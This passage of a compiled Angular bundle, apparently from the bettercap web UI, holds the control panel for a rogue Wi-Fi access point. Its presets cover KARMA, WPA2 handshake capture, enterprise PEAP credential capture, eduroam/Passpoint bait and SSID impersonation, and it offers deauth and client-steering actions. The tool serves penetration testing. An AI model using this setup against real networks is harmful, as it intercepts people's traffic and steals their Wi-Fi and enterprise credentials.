            ssids: [],
            findings: {
                credentials: [],
                identities: [],
                wpa3: [],
                bypasses: [],
                passpoint: [],
                leases: [],
                handshakes: []
            }
        };
    };
    RogueApComponent.prototype.defaultCfg = function () {
        return {
            'wifi.interface': '',
            'wifi.handshakes.file': '~/bettercap-wifi-handshakes.pcap',
            'wifi.rogue.ssid': 'FreeWiFi',
            'wifi.rogue.encryption': 'open',
            'wifi.rogue.bssid': '',
            'wifi.rogue.channel': '0',
            'wifi.rogue.password': '',
            'wifi.rogue.wpa3.wordlist': '',
            'wifi.rogue.wpa3.tdi': 'false',
            'wifi.rogue.owe_transition': 'false',
            'wifi.rogue.enterprise.cert': '',
            'wifi.rogue.enterprise.key': '',
            'wifi.rogue.enterprise.cn': '',
            'wifi.rogue.enterprise.tlv_bypass': 'false',
            'wifi.rogue.passpoint': 'false',
            'wifi.rogue.passpoint.ois': '5a03ba0000,001bc50460',
            'wifi.rogue.passpoint.realms': '',
            'wifi.rogue.passpoint.domains': '',
            'wifi.rogue.passpoint.mccmnc': '',
            'wifi.rogue.karma': 'true',
            'wifi.rogue.loud': 'false',
            'wifi.rogue.hidden': 'true',
            'wifi.rogue.modern_phy': 'true',
            'wifi.rogue.essid_strip': 'false',
            'wifi.rogue.pool': 'attwifi,xfinitywifi,Nintendo_Zone1,NZ@McD1,BTWiFi-with-FON,linksys,NETGEAR,FreeWifi',
            'wifi.rogue.pool.creds': 'Tesla Guest:abcd123456,sonoffDiy:20170618sn',
            'wifi.rogue.filter.ssid': '',
            'wifi.rogue.filter.ssid.mode': 'allow',
            'wifi.rogue.filter.mac': '',
            'wifi.rogue.filter.mac.mode': 'allow',
            'wifi.rogue.dhcp': 'true',
            'wifi.rogue.subnet': '10.0.0.0/24',
            'wifi.rogue.forward': 'true',
            'wifi.rogue.upstream': '',
            'wifi.rogue.route_overlap': 'true',
            'wifi.rogue.dhcp.routes': '',
            'wifi.rogue.forward_mcast': 'true',
            'wifi.rogue.captive_portal': '',
            'wifi.rogue.soft_deauth': 'true',
            'wifi.rogue.autosteer': 'false',
            'wifi.rogue.deauth.reason': '3',
            'wifi.rogue.ack_shadow': 'ibss',
            'wifi.rogue.shadow_ssid': 'shd-net'
        };
    };
    RogueApComponent.prototype.buildPresets = function () {
        return [
            {
                name: 'Open KARMA AP',
                description: 'Open network with DHCP/NAT, Internet sharing and KARMA.',
                fields: {
                    'wifi.rogue.ssid': 'FreeWiFi',
                    'wifi.rogue.encryption': 'open',
                    'wifi.rogue.karma': 'true',
                    'wifi.rogue.dhcp': 'true',
                    'wifi.rogue.forward': 'true'
                }
            },
            {
                name: 'WPA2 handshake capture',
                description: 'Impersonate a WPA2 network and capture half handshakes.',
                fields: {
                    'wifi.rogue.ssid': 'CorpWiFi',
                    'wifi.rogue.encryption': 'wpa2',
                    'wifi.rogue.password': '',
                    'wifi.rogue.soft_deauth': 'true',
                    'wifi.rogue.autosteer': 'false'
                }
            },
            {
                name: 'Working WPA2 AP',
                description: 'Serve a WPA2 network with a known password and forward traffic.',
                fields: {
                    'wifi.rogue.ssid': 'CorpWiFi',
                    'wifi.rogue.encryption': 'wpa2',
                    'wifi.rogue.password': 'sup3rs3cr3t',
                    'wifi.rogue.dhcp': 'true',
                    'wifi.rogue.forward': 'true'
                }
            },
            {
                name: 'WPA3 SAE dictionary',
                description: 'Test a wordlist online against WPA3 SAE clients.',
                fields: {
                    'wifi.rogue.ssid': 'CorpWiFi',
                    'wifi.rogue.encryption': 'wpa3',
                    'wifi.rogue.wpa3.wordlist': ''
                }
            },
            {
                name: 'Enterprise PEAP capture',
                description: 'Capture EAP identities and PEAP/MSCHAPv2/GTC credentials.',
                fields: {
                    'wifi.rogue.ssid': 'CorpWiFi',
                    'wifi.rogue.encryption': 'enterprise',
                    'wifi.rogue.enterprise.tlv_bypass': 'false',
                    'wifi.rogue.passpoint': 'false'
                }
            },
            {
                name: 'Passpoint bait',
                description: 'Advertise Hotspot 2.0/Passpoint on the enterprise persona.',
                fields: {
                    'wifi.rogue.ssid': 'eduroam',
                    'wifi.rogue.encryption': 'enterprise',
                    'wifi.rogue.passpoint': 'true',
                    'wifi.rogue.passpoint.realms': 'eduroam.org',
                    'wifi.rogue.passpoint.mccmnc': ''
                }
            },
            {
                name: 'OWE / Enhanced Open',
                description: 'Run an Opportunistic Wireless Encryption network.',
                fields: {
                    'wifi.rogue.ssid': 'CorpWiFi',
                    'wifi.rogue.encryption': 'owe'
                }
            },
            {
                name: 'Captive portal',
                description: 'Open AP with the built-in captive portal (set an existing directory).',
                fields: {
                    'wifi.rogue.ssid': 'FreeWiFi',
                    'wifi.rogue.encryption': 'open',
                    'wifi.rogue.dhcp': 'true',
                    'wifi.rogue.forward': 'false',
                    'wifi.rogue.captive_portal': '/tmp/rogue-portal'
                }
            },
            {
                name: 'Targeted SSID impersonation',
                description: 'Impersonate only selected SSIDs from the pool.',
                fields: {
                    'wifi.rogue.ssid': 'CorpWiFi',
                    'wifi.rogue.encryption': 'wpa2',
                    'wifi.rogue.password': '',
                    'wifi.rogue.pool': 'CorpWiFi,GuestNet',
                    'wifi.rogue.filter.ssid': 'CorpWiFi,GuestNet',
                    'wifi.rogue.filter.ssid.mode': 'allow'
                }
            }
        ];
    };
    RogueApComponent.prototype.moduleFrom = function (session, name) {
        if (!session || !session.modules) {
            return null;
        }
        for (var i = 0; i < session.modules.length; i++) {
            if (session.modules[i].name == name) {
                return session.modules[i];
            }
        }
        return null;
    };
    RogueApComponent.prototype.update = function (session) {
        if (!session) {
            return;
        }
        this.session = session;
        this.aliases = {};
        if (session.lan && session.lan.hosts) {
            for (var i = 0; i < session.lan.hosts.length; i++) {
                var h = session.lan.hosts[i];
                if (h.mac && h.alias) {
                    this.aliases[String(h.mac).toUpperCase()] = h.alias;
                }
            }
        }
        this.ifaceNames = [];
        if (session.interfaces) {
            for (var i = 0; i < session.interfaces.length; i++) {
                this.ifaceNames.push(session.interfaces[i].name);
            }
        }
        var wifi = this.moduleFrom(session, 'wifi');
        var rogue = wifi && wifi.state && wifi.state.rogue ? wifi.state.rogue : null;
        if (rogue) {
            this.snapshot = this.normalizeSnapshot(rogue);
            if (!this.formLoaded) {
                this.loadFromEnv(session);
                this.formLoaded = true;
            }
            else {
                this.syncFromEnvIfPristine();
            }
            if (!this.snapshot.running) {
                this.starting = false;
                this.stopping = false;
                this.liveTab = 'clients';
            }
            this.refreshDerived();
        }
    };
    RogueApComponent.prototype.normalizeSnapshot = function (rogue) {
        var snap = Object.assign({}, this.emptySnapshot(), rogue || {});
        if (!snap.clients) {
            snap.clients = [];
        }
        if (!snap.ssids) {
            snap.ssids = [];
        }
        if (!snap.findings) {
            snap.findings = {};
        }
        var findings = snap.findings;
        if (!findings.credentials) {
            findings.credentials = [];
        }
        if (!findings.identities) {
            findings.identities = [];
        }
        if (!findings.wpa3) {
            findings.wpa3 = [];
        }
        if (!findings.bypasses) {
            findings.bypasses = [];
        }
        if (!findings.passpoint) {
            findings.passpoint = [];
        }
        if (!findings.leases) {
            findings.leases = [];
        }
        if (!findings.handshakes) {
            findings.handshakes = [];
        }
        return snap;
    };
    RogueApComponent.prototype.updateEvents = function (events) {
        if (!events) {
            this.rogueEvents = [];
            return;
        }
        var out = [];
        for (var i = 0; i < events.length; i++) {
            var ev = events[i];
            if (ev && ev.tag && (ev.tag.indexOf('wifi.rogue.') === 0 || ev.tag == 'wifi.client.handshake')) {
                out.push(ev);
            }
        }
        out.reverse();
        this.rogueEvents = out;
    };
    RogueApComponent.prototype.loadFromEnv = function (session, quiet) {
        if (quiet === void 0) { quiet = false; }
        var sess = session || this.session || this.api.session;
        if (!sess || !sess.env || !sess.env.data) {
            return;
        }
        var env = sess.env.data;
        var cfg = this.defaultCfg();
        for (var i = 0; i < this.cfgKeys.length; i++) {
            var key = this.cfgKeys[i];
            if (env[key] !== undefined && env[key] !== null) {
                cfg[key] = String(env[key]);
            }
        }
        // reflect the effective default interface when wifi.interface is unset
        if (String(cfg['wifi.interface'] || '') === '' && sess.interface && sess.interface.hostname) {
            cfg['wifi.interface'] = sess.interface.hostname;
        }
        this.cfg = cfg;
        this.touched = false;
        if (!quiet) {
            this.error = '';
            this.status = '';
        }
        this.refreshDerived();
    };
    // Keep idle form fields in sync with the current environment (for
    // example after switching wifi.interface from the CLI or Advanced page)
    // as long as the operator has not edited the form.
    RogueApComponent.prototype.syncFromEnvIfPristine = function () {
        if (this.touched || this.snapshot.running || this.starting || this.stopping) {
            return;
        }
        if (!this.session || !this.session.env || !this.session.env.data) {
            return;
        }
        var env = this.session.env.data;
        for (var i = 0; i < this.cfgKeys.length; i++) {
            var key = this.cfgKeys[i];
            if (env[key] !== undefined && env[key] !== null) {
                var expected = String(env[key]);
                if (key == 'wifi.interface' && expected === '' && this.session.interface && this.session.interface.hostname) {
                    expected = this.session.interface.hostname;
                }
                if (String(this.cfg[key]) != expected) {
                    this.loadFromEnv(this.session, true);
                    return;
                }
            }
        }
    };
    RogueApComponent.prototype.reloadFromEnv = function () {
        this.loadFromEnv();
        this.status = 'Parameters reloaded from the current session.';
    };
    RogueApComponent.prototype.interfacePlaceholder = function () {
        var name = this.session && this.session.interface ? this.session.interface.hostname : '';
        return name ? 'default session interface (' + name + ')' : 'default session interface';
    };
    RogueApComponent.prototype.openConfig = function () {
        this.loadFromEnv(this.session);
        if (this.snapshot.running && this.snapshot.interface) {
            // while running, wifi.interface can temporarily point at the active
            // monitor vif; show the operator-selected interface instead
            this.cfg['wifi.interface'] = this.snapshot.interface;
            this.refreshDerived();
        }
        this.liveTab = 'config';
        this.error = '';
        this.status = '';
    };
    RogueApComponent.prototype.closeConfig = function () {
        this.liveTab = 'clients';
        this.touched = false;
        this.error = '';
        this.status = '';
        this.loadFromEnv(this.session, true);
    };
    RogueApComponent.prototype.applyPreset = function (preset) {
        var cfg = this.defaultCfg();
        cfg['wifi.interface'] = this.cfg['wifi.interface'] || '';
        cfg['wifi.handshakes.file'] = this.cfg['wifi.handshakes.file'] || cfg['wifi.handshakes.file'];
        var keys = Object.keys(preset.fields);
        for (var i = 0; i < keys.length; i++) {
            cfg[keys[i]] = String(preset.fields[keys[i]]);
        }
        this.cfg = cfg;
        this.touched = true;
        this.error = '';
        this.status = 'Preset loaded: ' + preset.name;
        this.refreshDerived();
    };
    RogueApComponent.prototype.updateField = function (key, value) {
        this.cfg[key] = value === null || value === undefined ? '' : String(value);
        this.onFormChange();
    };
    RogueApComponent.prototype.setBool = function (key, value) {
        this.cfg[key] = value ? 'true' : 'false';
        this.onFormChange();
    };
    RogueApComponent.prototype.setBoolFromEvent = function (key, event) {
        var checked = !!(event && event.target && event.target.checked);
        this.setBool(key, checked);
    };
    RogueApComponent.prototype.setStopCompetingFromEvent = function (event) {
        this.stopCompeting = !!(event && event.target && event.target.checked);
        this.refreshDerived();
    };
    RogueApComponent.prototype.onFormChange = function () {
        this.touched = true;
        this.error = '';
        this.status = '';
        this.refreshDerived();
    };
    RogueApComponent.prototype.isTrue = function (value) {
        return String(value).toLowerCase() === 'true';
    };
    RogueApComponent.prototype.encryption = function () {
        return String(this.cfg['wifi.rogue.encryption'] || 'open');
    };
    RogueApComponent.prototype.showPasswordField = function () {
        var enc = this.encryption();
        return enc == 'wpa2' || enc == 'wpa3' || enc == 'wpa3-only';
    };
    RogueApComponent.prototype.showWpa3Fields = function () {
        var enc = this.encryption();
        return enc == 'wpa3' || enc == 'wpa3-only';
    };
    RogueApComponent.prototype.showEnterpriseFields = function () {
        return this.encryption() == 'enterprise';
    };
    RogueApComponent.prototype.showPasspointFields = function () {
        return this.encryption() == 'enterprise' && this.isTrue(this.cfg['wifi.rogue.passpoint']);
    };
    RogueApComponent.prototype.showOweField = function () {
        return this.encryption() == 'open' || this.encryption() == 'owe';
    };
    RogueApComponent.prototype.addUnique = function (list, msg) {
        if (list.indexOf(msg) == -1) {
            list.push(msg);
        }
    };
    RogueApComponent.prototype.isKnownInterface = function (name) {
        for (var i = 0; i < this.ifaceNames.length; i++) {
            if (this.ifaceNames[i] == name) {
                return true;
            }
        }
        return false;
    };
    RogueApComponent.prototype.isValidCIDR = function (value) {
        var parts = value.split('/');
        if (parts.length != 2) {
            return false;
        }
        var octets = parts[0].split('.');
        if (octets.length != 4) {
            return false;
        }
        for (var i = 0; i < octets.length; i++) {
            if (!/^[0-9]+$/.test(octets[i])) {
                return false;
            }
            var n = parseInt(octets[i], 10);
            if (n < 0 || n > 255) {
                return false;
            }
        }
        if (!/^[0-9]+$/.test(parts[1])) {
            return false;
        }
        var bits = parseInt(parts[1], 10);
        return bits >= 0 && bits <= 32;
    };
    RogueApComponent.prototype.isValidMac = function (value) {
        return /^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$/.test(value);
    };
    RogueApComponent.prototype.quoteVal = function (value) {
        var s = value === null || value === undefined ? '' : String(value);
        if (s == '') {
            return '""';
        }
        if (s.indexOf('\n') >= 0 || s.indexOf('\r') >= 0) {
            return null;
        }
        var hasSemi = s.indexOf(';') >= 0;
        var hasDouble = s.indexOf('"') >= 0;
        var hasSingle = s.indexOf("'") >= 0;
        if (hasDouble && hasSingle) {
            return null;
        }
        var needsQuote = hasSemi || hasDouble || hasSingle || s != s.trim() || s.indexOf(' ') >= 0 || s.indexOf('\t') >= 0;
        if (!needsQuote) {
            return s;
        }
        if (!hasDouble) {
            return '"' + s + '"';
        }
        if (!hasSingle) {
            return "'" + s + "'";
        }
        return null;
    };
    RogueApComponent.prototype.buildSetCommands = function () {
        var cmds = [];
        for (var i = 0; i < this.cfgKeys.length; i++) {
            var key = this.cfgKeys[i];
            var value = this.quoteVal(this.cfg[key]);
            if (value !== null) {
                cmds.push('set ' + key + ' ' + value);
            }
        }
        return cmds;
    };
    RogueApComponent.prototype.refreshDerived = function () {
        var errors = [];
        var checks = [];
        var supported = !!this.snapshot.supported;
        var enc = this.encryption();
        checks.push({
            label: 'Platform',
            ok: supported,
            level: supported ? 'ok' : 'error',
            detail: supported ? 'Linux monitor/injection support available' : 'wifi.rogue is only supported on Linux'
        });
        if (!supported) {
            this.validationErrors = [];
            this.checks = checks;
            this.operatorWarning = false;
            this.commandPreview = '';
            return;
        }
        var competing = !!this.snapshot.recon_running || !!this.snapshot.bruteforce_running;
        if (!competing) {
            checks.push({ label: 'Radio ownership', ok: true, level: 'ok', detail: 'wifi.recon and wifi.bruteforce are off' });
        }
        else if (this.stopCompeting) {
            checks.push({ label: 'Radio ownership', ok: true, level: 'warn', detail: 'wifi.recon and/or wifi.bruteforce will be stopped before starting' });
        }
        else {
            checks.push({ label: 'Radio ownership', ok: false, level: 'error', detail: 'wifi.recon and/or wifi.bruteforce are running and must be stopped first' });
            this.addUnique(errors, 'wifi.recon and/or wifi.bruteforce must be off (enable "Stop competing modules" or stop them manually)');
        }
        var iface = String(this.cfg['wifi.interface'] || '');
        var currentIface = this.session && this.session.interface ? this.session.interface.hostname : '';
        if (!iface) {
            checks.push({ label: 'Interface', ok: true, level: 'ok', detail: 'Default session interface' + (currentIface ? ' (' + currentIface + ')' : '') });
        }
        else if (this.isKnownInterface(iface)) {
            checks.push({ label: 'Interface', ok: true, level: 'ok', detail: iface });
        }
        else if (/^usb([0-9]+|:[0-9a-fA-F:]+)$/i.test(iface)) {
            checks.push({ label: 'Interface', ok: true, level: 'ok', detail: 'USB radio selector ' + iface });
        }
        else {
            checks.push({ label: 'Interface', ok: false, level: 'warn', detail: 'Interface not listed in this session; verify it exists on the bettercap host' });
        }
        this.operatorWarning = !iface || (!!currentIface && iface == currentIface);
        if (this.operatorWarning) {
            checks.push({
                label: 'Operator connection',
                ok: true,
                level: 'warn',
                detail: 'Selected interface matches the session interface. If your browser reaches bettercap through it, the UI connection will drop when the rogue AP starts.'
            });
        }
        var validEnc = ['open', 'wpa2', 'wpa3', 'wpa3-only', 'enterprise', 'owe'];
        if (validEnc.indexOf(enc) == -1) {
            this.addUnique(errors, 'wifi.rogue.encryption: invalid security mode "' + enc + '"');
        }
        var bssid = String(this.cfg['wifi.rogue.bssid'] || '').trim();
        if (bssid != '' && !this.isValidMac(bssid)) {
            this.addUnique(errors, 'wifi.rogue.bssid: expected a MAC address like aa:bb:cc:dd:ee:ff');
        }
        var channelStr = String(this.cfg['wifi.rogue.channel'] || '0').trim();
        if (!/^[0-9]+$/.test(channelStr)) {
            this.addUnique(errors, 'wifi.rogue.channel: expected 0 (keep current) or a channel number');
        }
        else {
            var ch = parseInt(channelStr, 10);
            if (ch < 0 || ch > 233) {
                this.addUnique(errors, 'wifi.rogue.channel: channel must be between 0 and 233');
            }
        }
        var subnet = String(this.cfg['wifi.rogue.subnet'] || '').trim();
        if (subnet == '' || !this.isValidCIDR(subnet)) {
            this.addUnique(errors, 'wifi.rogue.subnet: expected an IPv4 CIDR like 10.0.0.0/24');
        }
        var routes = String(this.cfg['wifi.rogue.dhcp.routes'] || '').split(',');
        for (var i = 0; i < routes.length; i++) {
            var route = routes[i].trim();
            if (route != '' && !this.isValidCIDR(route)) {
                this.addUnique(errors, 'wifi.rogue.dhcp.routes: invalid CIDR "' + route + '"');
            }
        }
        var captive = String(this.cfg['wifi.rogue.captive_portal'] || '').trim();
        if (captive != '' && !this.isTrue(this.cfg['wifi.rogue.dhcp'])) {
            this.addUnique(errors, 'wifi.rogue.captive_portal requires wifi.rogue.dhcp on');
        }
        if (captive != '') {
            checks.push({ label: 'Captive portal', ok: true, level: 'warn', detail: 'Path "' + captive + '" must be an existing directory on the bettercap host' });
        }
        var poolCreds = String(this.cfg['wifi.rogue.pool.creds'] || '').split(',');
        for (var i = 0; i < poolCreds.length; i++) {
            var entry = poolCreds[i].trim();
            if (entry == '') {
                continue;
            }
            var idx = entry.indexOf(':');
            if (idx <= 0 || idx == entry.length - 1) {
                this.addUnique(errors, 'wifi.rogue.pool.creds: invalid entry "' + entry + '" (expected ssid:password)');
            }
        }
        var ois = String(this.cfg['wifi.rogue.passpoint.ois'] || '').split(',');
        for (var i = 0; i < ois.length; i++) {
            var oi = ois[i].trim();
            if (oi == '') {
                continue;
            }
            if (!/^[0-9a-fA-F]+$/.test(oi) || oi.length < 6 || oi.length > 10 || oi.length % 2 != 0) {
                this.addUnique(errors, 'wifi.rogue.passpoint.ois: invalid OI "' + oi + '" (expected 3-5 bytes hex)');
            }
        }
        var mccmnc = String(this.cfg['wifi.rogue.passpoint.mccmnc'] || '').trim();
        if (mccmnc != '' && !/^[0-9]{5,6}$/.test(mccmnc)) {
            this.addUnique(errors, 'wifi.rogue.passpoint.mccmnc: expected 5 or 6 digits');
        }
        var reason = String(this.cfg['wifi.rogue.deauth.reason'] || '').trim();
        if (!/^[0-9]+$/.test(reason)) {
            this.addUnique(errors, 'wifi.rogue.deauth.reason: expected a numeric reason code');
        }
        else if (parseInt(reason, 10) < 0 || parseInt(reason, 10) > 65535) {
            this.addUnique(errors, 'wifi.rogue.deauth.reason: expected a value between 0 and 65535');
        }
        if (enc == 'wpa3' || enc == 'wpa3-only') {
            var wl = String(this.cfg['wifi.rogue.wpa3.wordlist'] || '').trim();
            if (wl == '') {
                checks.push({ label: 'WPA3 dictionary', ok: true, level: 'warn', detail: 'No wordlist set; only clients that complete SAE with the configured password are reported' });
            }
            else {
                checks.push({ label: 'WPA3 dictionary', ok: true, level: 'ok', detail: wl + ' (must be readable on the bettercap host)' });
            }
        }
        if (enc == 'wpa2' && String(this.cfg['wifi.rogue.password'] || '') == '') {
            checks.push({ label: 'WPA2 mode', ok: true, level: 'warn', detail: 'No password set: the rogue captures half handshakes instead of offering a working connection' });
        }
        for (var i = 0; i < this.cfgKeys.length; i++) {
            var key = this.cfgKeys[i];
            var value = String(this.cfg[key] === null || this.cfg[key] === undefined ? '' : this.cfg[key]);
            if (value.indexOf('\n') >= 0 || value.indexOf('\r') >= 0) {
                this.addUnique(errors, key + ': newlines are not allowed in parameter values');
            }
            if (value.indexOf('"') >= 0 && value.indexOf("'") >= 0) {
                this.addUnique(errors, key + ': values containing both single and double quotes are not supported by the command parser');
            }
        }
        this.validationErrors = errors;
        this.checks = checks;
        var preview = [];
        if (this.snapshot.running) {
            preview.push('wifi.rogue off');
        }
        if (this.stopCompeting) {
            if (this.snapshot.recon_running) {
                preview.push('wifi.recon off');
            }
            if (this.snapshot.bruteforce_running) {
                preview.push('wifi.bruteforce off');
            }
        }
        preview = preview.concat(this.buildSetCommands());
        preview.push('wifi.rogue on');
        this.commandPreview = preview.join('\n');
    };
    RogueApComponent.prototype.extractError = function (err) {
        if (!err) {
            return 'Unknown error';
        }
        if (typeof err.error === 'string' && err.error.trim() != '') {
            return err.error.trim();
        }
        if (err.error && err.error.error) {
            return String(err.error.error);
        }
        if (err.message) {
            return String(err.message);
        }
        return String(err);
    };
    RogueApComponent.prototype.runCommandAt = function (cmds, idx, onDone) {
        var _this = this;
        if (idx >= cmds.length) {
            onDone();
            return;
        }
        this.api.cmd(cmds[idx], true).subscribe(function (res) {
            _this.runCommandAt(cmds, idx + 1, onDone);
        }, function (err) {
            _this.starting = false;
            _this.stopping = false;
            _this.error = _this.extractError(err);
            _this.status = '';
        });
    };
    RogueApComponent.prototype.start = function (restart) {
        var _this = this;
        if (restart === void 0) { restart = false; }
        if (this.starting || this.stopping) {
            return;
        }
        this.refreshDerived();
        if (!this.snapshot.supported) {
            this.error = 'wifi.rogue is only supported on Linux';
            return;
        }
        if (this.validationErrors.length > 0) {
            this.error = 'Fix the validation errors before starting the rogue AP.';
            return;
        }
        if (!this.stopCompeting && (this.snapshot.recon_running || this.snapshot.bruteforce_running)) {
            this.error = 'wifi.recon and/or wifi.bruteforce are running and must be stopped first.';
            return;
        }
        var willStopRogue = this.snapshot.running || restart;
        var stopRecon = this.stopCompeting && this.snapshot.recon_running;
        var stopBrute = this.stopCompeting && this.snapshot.bruteforce_running;
        var actions = [];
        if (willStopRogue) {
            actions.push('restart the rogue AP');
        }
        if (stopRecon) {
            actions.push('stop wifi.recon');
        }
        if (stopBrute) {
            actions.push('stop wifi.bruteforce');
        }
        if (actions.length > 0) {
            if (!confirm('This will ' + actions.join(', ') + '. Continue?')) {
                return;
            }
        }
        if (this.operatorWarning) {
            if (!confirm('The selected wireless interface is the current session interface. If your browser reaches bettercap through it, the UI connection will be lost when the rogue AP starts. Continue anyway?')) {
                return;
            }
        }
        var cmds = [];
        if (willStopRogue) {
            cmds.push('wifi.rogue off');
        }
        if (stopRecon) {
            cmds.push('wifi.recon off');
        }
        if (stopBrute) {
            cmds.push('wifi.bruteforce off');
        }
        cmds = cmds.concat(this.buildSetCommands());
        cmds.push('wifi.rogue on');
        this.starting = true;
        this.error = '';
        this.status = willStopRogue ? 'Restarting rogue AP...' : 'Starting rogue AP...';
        this.runCommandAt(cmds, 0, function () {
            _this.starting = false;
            _this.touched = false;
            _this.liveTab = 'clients';
            _this.status = willStopRogue ? 'Rogue AP restart requested.' : 'Rogue AP start requested.';
        });
    };
    RogueApComponent.prototype.stop = function () {
        var _this = this;
        if (this.stopping || this.starting) {
            return;
        }
        this.stopping = true;
        this.error = '';
        this.status = 'Stopping rogue AP...';
        this.api.cmd('wifi.rogue off', true).subscribe(function (res) {
            _this.stopping = false;
            _this.status = 'Rogue AP stopped.';
            _this.liveTab = 'clients';
        }, function (err) {
            _this.stopping = false;
            _this.error = _this.extractError(err);
            _this.status = '';
        });
    };
    RogueApComponent.prototype.runAction = function (cmd, okMsg) {
        var _this = this;
        this.error = '';
        this.status = '';
        this.api.cmd(cmd, true).subscribe(function (res) {
            _this.status = okMsg;
        }, function (err) {
            _this.error = _this.extractError(err);
        });
    };
    RogueApComponent.prototype.deauth = function (client) {
        this.runAction('wifi.rogue.deauth ' + client.mac, 'Deauth sent to ' + client.mac);
    };
    RogueApComponent.prototype.btm = function (client) {
        this.runAction('wifi.rogue.btm ' + client.mac, 'BTM steering sent to ' + client.mac);
    };
    RogueApComponent.prototype.copy = function (text, label) {
        if (!text) {
            return;
        }
        this.clipboard.copy(text);
        this.status = 'Copied ' + (label ? label : text) + ' to clipboard.';
    };
    RogueApComponent.prototype.aliasFor = function (mac) {
        if (!mac) {
            return '';
        }
        return this.aliases[String(mac).toUpperCase()] || '';
    };
    RogueApComponent.prototype.timeLabel = function (value) {
        if (!value) {
            return '-';
        }
        var d = new Date(value);
        if (isNaN(d.getTime()) || d.getFullYear() < 2000) {
            return '-';
        }
        return d.toLocaleTimeString();
    };
    RogueApComponent.prototype.findingsTotal = function () {
        var f = this.snapshot.findings;
        if (!f) {
            return 0;
        }
        return (f.credentials ? f.credentials.length : 0) +
            (f.identities ? f.identities.length : 0) +
            (f.wpa3 ? f.wpa3.length : 0) +
            (f.bypasses ? f.bypasses.length : 0) +
            (f.passpoint ? f.passpoint.length : 0) +
            (f.leases ? f.leases.length : 0) +
            (f.handshakes ? f.handshakes.length : 0);
    };
    RogueApComponent.prototype.hasFindings = function () {
        return this.findingsTotal() > 0;
    };
    RogueApComponent.prototype.secretKey = function (section, index, field) {
        return section + ':' + index + ':' + field;
    };
    RogueApComponent.prototype.isRevealed = function (key) {
        return !!this.revealed[key];
    };
    RogueApComponent.prototype.toggleReveal = function (key) {
        this.revealed[key] = !this.revealed[key];
    };
    RogueApComponent.prototype.secretDisplay = function (value, key) {
        if (value === null || value === undefined || value === '') {
            return '-';
        }
        if (this.isRevealed(key)) {
            return String(value);
        }
        return '••••••••';
    };
    RogueApComponent.prototype.joinIds = function (ids) {
        if (!ids || ids.length == 0) {
            return '-';
        }
        return ids.join(', ');
    };
    RogueApComponent.prototype.downloadHandshake = function (filePath) {
        var _this = this;
        if (!filePath) {
            return;
        }
        this.api.readFile(filePath).subscribe(function (val) {
            var parts = filePath.split('/');
            var fileName = parts[parts.length - 1];
            var file = new File([val], fileName, { type: 'application/octet-stream' });
            var url = window['URL'] || window['webkitURL'];
            var downloadLink = document.createElement('a');
            downloadLink.href = url.createObjectURL(file);
            downloadLink.target = '_self';
            downloadLink.download = fileName;
            document.body.appendChild(downloadLink);
            downloadLink.click();
            document.body.removeChild(downloadLink);
        }, function (err) {
            _this.error = _this.extractError(err);
        });
    };
    RogueApComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-rogue-ap',
            template: __webpack_require__(/*! ./rogue-ap.component.html */ "./src/app/components/rogue-ap/rogue-ap.component.html"),
            styles: [__webpack_require__(/*! ./rogue-ap.component.scss */ "./src/app/components/rogue-ap/rogue-ap.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_3__["ClipboardService"]])
    ], RogueApComponent);
    return RogueApComponent;
}());



/***/ }),

/***/ "./src/app/components/search.pipe.ts":
/*!*******************************************!*\
  !*** ./src/app/components/search.pipe.ts ***!
  \*******************************************/
/*! exports provided: SearchPipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SearchPipe", function() { return SearchPipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var SearchPipe = /** @class */ (function () {
    function SearchPipe() {
    }
    SearchPipe.prototype.transform = function (values, term) {
        return values.filter(function (x) {
            if (term.length < 3)
                return true;
            term = term.toLowerCase();
            for (var field in x) {
                var val = JSON.stringify(x[field]);
                if (val.toLowerCase().includes(term)) {
                    return true;
                }
            }
            return false;
        });
    };
    SearchPipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'search' })
    ], SearchPipe);
    return SearchPipe;
}());



/***/ }),

/***/ "./src/app/components/signal-indicator/signal-indicator.component.html":
/*!*****************************************************************************!*\
  !*** ./src/app/components/signal-indicator/signal-indicator.component.html ***!
  \*****************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"signal-indicator--wrapper\" placement=\"right\" ngbTooltip=\"{{ signalstrength + ' dBm' }}\" [ngClass]=\"{\n 'step__1': signal === 1,\n 'step__2': signal === 2,\n 'step__3': signal === 3,\n 'step__4': signal === 4\n }\">\n  <span class=\"signal-indicator--step signal-indicator__step1\" [class.currentStep]=\"signal >= 1\"></span>\n  <span class=\"signal-indicator--step signal-indicator__step2\" [class.currentStep]=\"signal >= 2\"></span>\n  <span class=\"signal-indicator--step signal-indicator__step3\" [class.currentStep]=\"signal >= 3\"></span>\n  <span class=\"signal-indicator--step signal-indicator__step4\" [class.currentStep]=\"signal === 4\"></span>\n</div>\n"

/***/ }),

/***/ "./src/app/components/signal-indicator/signal-indicator.component.scss":
/*!*****************************************************************************!*\
  !*** ./src/app/components/signal-indicator/signal-indicator.component.scss ***!
  \*****************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

